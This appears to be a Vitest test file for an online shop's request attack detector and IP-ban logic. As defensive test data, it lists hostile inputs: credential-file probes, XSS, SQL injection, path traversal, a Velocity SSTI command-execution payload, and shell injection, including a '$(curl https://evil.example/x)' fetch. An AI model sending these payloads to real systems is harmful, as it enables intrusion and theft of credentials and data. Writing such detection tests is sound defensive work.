import { describe, expect, it } from 'vitest'
import { detectAttack } from '@/lib/security/attack-detect'
import {
  addStrike,
  banKey,
  isBannableIp,
  normalizeIp,
} from '@/lib/security/ip-bans'

describe('detectAttack: attacks are caught', () => {
  const attacks: [string, string][] = [
    ['/wp-config.php', ''],
    ['/wp-admin/', ''],
    ['/wp-login.php', ''],
    ['/xmlrpc.php', ''],
    ['/phpmyadmin/index.php', ''],
    ['/.env', ''],
    ['/.env.local', ''],
    ['/.git/config', ''],
    ['/config.php', ''],
    ['/backup.sql', ''],
    ['/catalog', '?q=%3Cscript%3Ealert(1)%3C/script%3E'],
    ['/search', "?q=' OR '1'='1"],
    ['/search', '?q=1 UNION SELECT password FROM users'],
    ['/product/x', '?id=1; DROP TABLE products'],
    ['/catalog', '?q=%3Csvg onload=alert(1)%3E'],
    ['/catalog', '?redirect=javascript:alert(document.cookie)'],
    ['/uploads/../../etc/passwd', ''],
    ['/catalog', '?file=%2e%2e%2f%2e%2e%2fetc%2fpasswd'],
    // The 2026-12-31 scanner payload against powerfox.shop (Velocity SSTI).
    [
      '/_next/static/chunks/app/(%23set($engine=%22%22)%0A%23set($proc=$engine.getClass().forName(%22java.lang.Runtime%22).getRuntime().exec(%22sleep%2015%22)))/checkout/page.js',
      '',
    ],
    ['/catalog', '?x={{constructor.constructor("return process")()}}'],
    ['/catalog', '?q=;cat /etc/passwd'],
    ['/catalog', '?q=$(curl https://evil.example/x)'],
    ['/ru/wp-config.php.bak', ''],
    // A stray "%" used to switch decoding off and hide the rest.
    ['/catalog', '?a=%&q=%3Cscript%3Ealert(1)'],
    ['/catalog', '?a=%ff&q=%3Cscript%3Ealert(1)'],
    ['/catalog', '?q=%253Cscript%253E'],
    ['/catalog', '?file=photo.jpg%00.txt'],
    ['/.svn/entries', ''],
    ['/.aws/credentials', ''],
    ['/actuator/env', ''],
    ['/search', "?q=1' --"],
  ]
  it.each(attacks)('%s%s', (path, search) => {
    expect(detectAttack(path, search)).not.toBeNull()
  })
})

describe('detectAttack: legitimate shop traffic passes', () => {
  const legit: [string, string][] = [
    ['/', ''],
    ['/catalog', ''],
    ['/catalog', '?q=кабель+usb-c'],
    ['/catalog', '?q=O%27Brien'],
    ['/search', '?q=чохол+для+iphone+15'],
    ['/search', "?q=l'oreal+shampoo"],
    ['/catalog', '?brand=selecta&sort=price'],
    ['/catalog', '?q=union+jack+футболка'],
    ['/product/kabel-usb', '?variant=2'],
    ['/ru/product/kabel-usb', ''],
    ['/checkout', '?promo=NOVYI2027'],
    ['/api/v1/products', '?search=зарядка&limit=20'],
    ['/api/payments/wayforpay/callback', ''],
    ['/account/login', '?redirect=/account/orders'],
    ['/catalog', '?q=100%25+бавовна'],
    ['/articles/yak-obraty-kabel', ''],
    ['/catalog', '?price_min=100&price_max=500&in_stock=1'],
    ['/search', '?q=script+для+фото'],
    ['/search', '?q=env+товари'],
    // Each of these used to ban the shopper.
    ['/search', '?q=Velocity'],
    ['/search', '?q=gospel'],
    ['/search', '?q=spelling+book'],
    ['/', '?utm_campaign=velocity_sale'],
    ['/search', "?q=19'+%232"],
    ['/search', '?q=usb;+id+card'],
    ['/search', '?q=JavaScript:+The+Good+Parts'],
    ['/search', '?q=drop+table+lamp'],
    ['/category/telescope', ''],
    ['/telescope', ''],
    ['/product/actuator', ''],
    // Old links of a shop that moved from OpenCart or WordPress.
    ['/index.php', '?route=product/product&product_id=50'],
    ['/wp-content/uploads/2020/01/photo.jpg', ''],
  ]
  it.each(legit)('%s%s', (path, search) => {
    expect(detectAttack(path, search)).toBeNull()
  })
})

describe('ip ban logic', () => {
  it('a doubtful request bans only from the third time', () => {
    const now = 1_000_000
    expect(addStrike('203.0.113.50', now)).toBe(false)
    expect(addStrike('203.0.113.50', now + 1)).toBe(false)
    expect(addStrike('203.0.113.50', now + 2)).toBe(true)
    expect(addStrike('203.0.113.51', now)).toBe(false)
    expect(addStrike('203.0.113.51', now + 1)).toBe(false)
    expect(addStrike('203.0.113.51', now + 11 * 60_000)).toBe(false)
  })

  it('an IPv6 ban covers the whole /64, mapped IPv4 is plain IPv4', () => {
    expect(banKey('2001:DB8:1:2:aaaa::1')).toBe('2001:db8:1:2::/64')
    expect(banKey('2001:db8:1:2::9')).toBe(banKey('2001:db8:1:2:ffff:1:2:3'))
    expect(banKey('2001:db8:1:2::/64')).toBe('2001:db8:1:2::/64')
    expect(banKey('::ffff:203.0.113.7')).toBe('203.0.113.7')
  })

  it('a long hostile URL is checked quickly', () => {
    const started = performance.now()
    for (const part of ['<svg ', '${', '{{', 'select ', "'", '../', '%25', ';', '/wp-content/']) {
      detectAttack('/catalog', `?q=${part.repeat(Math.floor(16_000 / part.length))}`)
      detectAttack(`/${part.repeat(Math.floor(16_000 / part.length))}`)
    }
    expect(performance.now() - started).toBeLessThan(500)
  })

  it('private and loopback addresses are never bannable', () => {
    for (const ip of ['127.0.0.1', '10.0.0.5', '172.17.0.1', '162.158.1.1', '192.168.1.10', '::1', 'fe80::1', 'unknown', '', 'garbage']) {
      expect(isBannableIp(ip)).toBe(false)
    }
    expect(isBannableIp('9.246.55.143')).toBe(true)
    expect(isBannableIp('203.0.113.7')).toBe(true)
  })

  it('normalizeIp trims, lowercases, drops zone', () => {
    expect(normalizeIp(' 2001:DB8::1%eth0 ')).toBe('2001:db8::1')
  })
})
